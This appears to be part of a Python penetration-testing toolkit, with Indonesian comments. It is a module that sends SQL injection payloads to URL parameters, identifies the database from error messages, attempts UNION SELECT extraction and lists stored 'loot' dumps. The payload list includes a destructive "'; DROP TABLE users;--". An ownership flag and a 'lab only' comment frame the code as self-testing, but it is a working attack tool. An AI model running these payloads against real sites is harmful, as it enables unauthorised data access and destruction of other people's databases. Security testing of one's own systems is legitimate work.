# ===================== DB AUDIT / SQLI (SELF TARGET) =====================

SQL_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_.*",
    r"valid MySQL result",
    r"PostgreSQL.*ERROR",
    r"Warning.*pg_.*",
    r"SQLite/JDBCDriver",
    r"SQLite.Exception",
    r"System.Data.SQLite.SQLiteException",
    r"ORA-[0-9]{5}",
    r"Oracle error",
    r"Microsoft OLE DB Provider for ODBC Drivers",
    r"Microsoft Access Driver",
    r"Unclosed quotation mark after the character string",
    r"quoted string not properly terminated",
]


def _sqli_payloads():
    return [
        "'", "\"", "' OR '1'='1", "' OR 1=1--",
        "' UNION SELECT NULL--", "1' AND SLEEP(3)--",
        "admin'--", "'; DROP TABLE users;--",
    ]


def sqli_detect(base_url, param_name, timeout=8):
    """Deteksi error-based SQLi ringan. Return (vuln, evidence, db_type)."""
    vuln = False
    evidence = ""
    db_type = "unknown"
    for p in _sqli_payloads():
        try:
            r = requests.get(base_url, params={param_name: p},
                             timeout=timeout, verify=False,
                             headers={"User-Agent": WEB_UA})
            body = r.text.lower()
            for pat in SQL_ERROR_PATTERNS:
                if re.search(pat, r.text, re.I):
                    vuln = True
                    evidence = f"{p} -> {r.status_code} match: {pat}"
                    if "mysql" in body:
                        db_type = "mysql"
                    elif "postgres" in body or "pg_" in body:
                        db_type = "postgres"
                    elif "sqlite" in body:
                        db_type = "sqlite"
                    elif "ora-" in body or "oracle" in body:
                        db_type = "oracle"
                    elif "microsoft" in body or "access driver" in body:
                        db_type = "mssql"
                    break
            if vuln:
                break
        except Exception:
            continue
    return vuln, evidence, db_type


def sqli_dump(base_url, param_name, db_type="mysql", max_cols=6):
    """Dump ringan via UNION SELECT (hanya untuk lab sendiri)."""
    dumped = []
    for col in range(1, max_cols + 1):
        placeholder = ",".join(["NULL"] * (col - 1) + ["version()"])
        payload = f"' UNION SELECT {placeholder}--"
        try:
            r = requests.get(base_url, params={param_name: payload},
                             timeout=10, verify=False,
                             headers={"User-Agent": WEB_UA})
            if r.status_code == 200 and len(r.text) < 200_000:
                dumped.append({
                    "columns": col, "payload": payload,
                    "status": r.status_code, "size": len(r.text),
                    "sample": r.text[:300],
                })
        except Exception:
            continue
    return dumped


def cmd_sqli(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)
    db = init_db(args)

    console.rule(f"[bold red]DB AUDIT / SQLI: {url}[/bold red]")
    t0 = time.time()

    params = args.param.split(",") if args.param else []
    if not params:
        # Auto-detect dari query string
        q = urlparse(url).query
        params = [p.split("=")[0] for p in q.split("&") if "=" in p]
        if not params:
            console.print("[yellow]Tidak ada parameter. Pakai ?id=1 atau --param id[/yellow]")
            return

    all_rows = []
    for p in params:
        console.print(f"[cyan]Testing param: {p}[/cyan]")
        vuln, ev, dbt = sqli_detect(url, p)
        if vuln:
            console.print(f"[red]VULN param={p} db={dbt} evidence={ev}[/red]")
            rows = sqli_dump(url, p, db_type=dbt)
            console.print(f"[yellow]Dump columns={len(rows)}[/yellow]")
            all_rows.extend(rows)
            if db:
                db.save_db_dump(url, url, p, dbt, "unknown", rows)
        else:
            console.print(f"[green]Param {p}: no error-based SQLi[/green]")

    if db and all_rows:
        db.log_scan(url, "sqli", len(all_rows))

    console.print(Panel.fit(
        f"Total dumped: {len(all_rows)}\nDurasi: {time.time() - t0:.2f}s",
        title="SQLI Summary",
    ))
    if db:
        db.close()


def cmd_loot_addon(args):
    """Bagian tambahan untuk loot action dbdump."""
    db = init_db(args)
    if not db:
        return
    if args.action == "dbdump":
        raw = getattr(args, "target", None)
        sql = ("SELECT target, endpoint, param, db_type, table_name, "
               "row_count, dumped_at FROM db_dump")
        params = ()
        if raw:
            sql += " WHERE LOWER(target) LIKE ?"
            params = (f"%{raw.lower()}%",)
        sql += " ORDER BY dumped_at DESC"
        rows = db.query(sql, params)
        t = Table(title=f"DB Dump ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Endpoint", "Param", "DB", "Table", "Rows", "When"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["target"], r["endpoint"], r["param"],
                      r["db_type"], r["table_name"],
                      str(r["row_count"]), r["dumped_at"][:16])
        console.print(t)
    db.close()
